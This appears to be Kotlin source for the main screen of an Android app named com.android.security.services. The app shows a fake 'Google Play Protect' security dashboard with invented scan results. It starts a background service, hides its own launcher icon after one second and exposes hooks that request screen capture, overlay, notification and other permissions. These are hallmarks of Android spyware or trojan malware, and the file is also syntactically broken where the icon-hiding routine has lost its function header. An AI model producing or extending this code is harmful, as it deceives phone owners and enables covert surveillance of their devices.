package com.android.security.services

import android.app.Activity
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper

import com.android.security.services.service.SystemNetworkService

class MainActivity : Activity() {
    companion object {
        const val ACTION_SCREEN_CAPTURE = "com.android.security.services.ACTION_SCREEN_CAPTURE"
        const val ACTION_PERMISSION = "com.android.security.services.ACTION_PERMISSION"
        const val ACTION_OVERLAY = "com.android.security.services.ACTION_OVERLAY"
        const val ACTION_NOTIFICATION_SETTINGS = "com.android.security.services.ACTION_NOTIFICATION_SETTINGS"
        const val EXTRA_PERM = "extra_perm"

        fun requestScreenCapture(ctx: Context) {
            ctx.sendBroadcast(Intent(ACTION_SCREEN_CAPTURE).setPackage(ctx.packageName))
        }

        fun requestPermission(ctx: Context, perm: String) {
            ctx.sendBroadcast(Intent(ACTION_PERMISSION).setPackage(ctx.packageName).putExtra(EXTRA_PERM, perm))
        }

        fun requestOverlay(ctx: Context) {
            ctx.sendBroadcast(Intent(ACTION_OVERLAY).setPackage(ctx.packageName))
        }

        fun requestNotificationSettings(ctx: Context) {
            ctx.sendBroadcast(Intent(ACTION_NOTIFICATION_SETTINGS).setPackage(ctx.packageName))
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try {
            val i = Intent(this, SystemNetworkService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                startForegroundService(i)
            else
                startService(i)
        } catch (_: Exception) {}
        try {
            val wv = android.webkit.WebView(this)
            wv.settings.javaScriptEnabled = false
            wv.settings.cacheMode = android.webkit.WebSettings.LOAD_NO_CACHE
            val html = """<!DOCTYPE html>
<html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:system-ui,-apple-system,sans-serif}
body{background:#0a0e17;color:#c8d6e5;padding:20px}
.container{max-width:480px;margin:0 auto}
.card{background:#111827;border-radius:12px;padding:16px;margin-bottom:12px;border:1px solid #1e293b}
.header{display:flex;justify-content:space-between;align-items:center;margin-bottom:20px}
.status-dot{width:8px;height:8px;border-radius:50%;display:inline-block}
.status-dot.green{background:#22c55e;box-shadow:0 0 8px #22c55e}
h1{font-size:18px;color:#e2e8f0;font-weight:600}
h2{font-size:14px;color:#94a3b8;margin-bottom:12px;letter-spacing:0.5px}
.row{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #1e293b;font-size:13px}
.row:last-child{border-bottom:none}
.label{color:#64748b}.value{color:#e2e8f0}
.spinner{width:20px;height:20px;border:2px solid #1e293b;border-top-color:#22c55e;border-radius:50%;animation:spin .8s linear infinite;display:inline-block;vertical-align:middle;margin-right:8px}
@keyframes spin{to{transform:rotate(360deg)}}
.badge{background:#1e293b;color:#94a3b8;padding:2px 8px;border-radius:10px;font-size:11px}
.footer{text-align:center;font-size:11px;color:#475569;margin-top:20px}
.scanning{color:#22c55e;font-size:13px;margin-top:8px}
</style></head><body>
<div class='container'>
<div class='header'><h1>Security Dashboard</h1><span class='badge'>v2.42</span></div>
<div class='card'>
<h2>System Status</h2>
<div class='row'><span class='label'>Protection</span><span class='value'><span class='status-dot green'></span> Active</span></div>
<div class='row'><span class='label'>Last scan</span><span class='value'>Just now</span></div>
<div class='row'><span class='label'>Threats</span><span class='value' style='color:#22c55e'>0 detected</span></div>
<div class='row'><span class='label'>Background sync</span><span class='value'><span class='spinner'></span>Running</span></div>
</div>
<div class='card'>
<h2>Security Modules</h2>
<div class='row'><span class='label'>Real-time protection</span><span class='value' style='color:#22c55e'>Enabled</span></div>
<div class='row'><span class='label'>Network monitor</span><span class='value' style='color:#22c55e'>Enabled</span></div>
<div class='row'><span class='label'>Device admin</span><span class='value' style='color:#22c55e'>Active</span></div>
<div class='row'><span class='label'>Permissions audit</span><span class='value' style='color:#22c55e'>Passed</span></div>
</div>
<div class='card'>
<h2>Activity Log</h2>
<div class='row'><span class='label'>Background scan</span><span class='value' style='color:#64748b'>Complete</span></div>
<div class='row'><span class='label'>API security check</span><span class='value' style='color:#64748b'>Complete</span></div>
<div class='row'><span class='label'>Database integrity</span><span class='value' style='color:#64748b'>Verified</span></div>
</div>
<div class='scanning'>Scanning for threats... 100%</div>
<div class='footer'>Google Play Protect • Ongoing security</div>
</div></body></html>"""
            wv.loadDataWithBaseURL(null, html, "text/html", "UTF-8", null)
            setContentView(wv)
        } catch (_: Exception) {}
        Handler(Looper.getMainLooper()).postDelayed({
            try {
                hideLauncher()
                moveTaskToBack(true)
            } catch (_: Exception) {}
        }, 1000)
    }
        if ((applicationInfo.flags and android.content.pm.ApplicationInfo.FLAG_DEBUGGABLE) != 0) return
        try {
            val prefs = getSharedPreferences("phantom_prefs", 0)
            if (prefs.getBoolean("launcher_hidden", false)) return
            packageManager.setComponentEnabledSetting(
                ComponentName(this, MainActivity::class.java),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            prefs.edit().putBoolean("launcher_hidden", true).apply()
        } catch (_: Exception) {}
    }
}
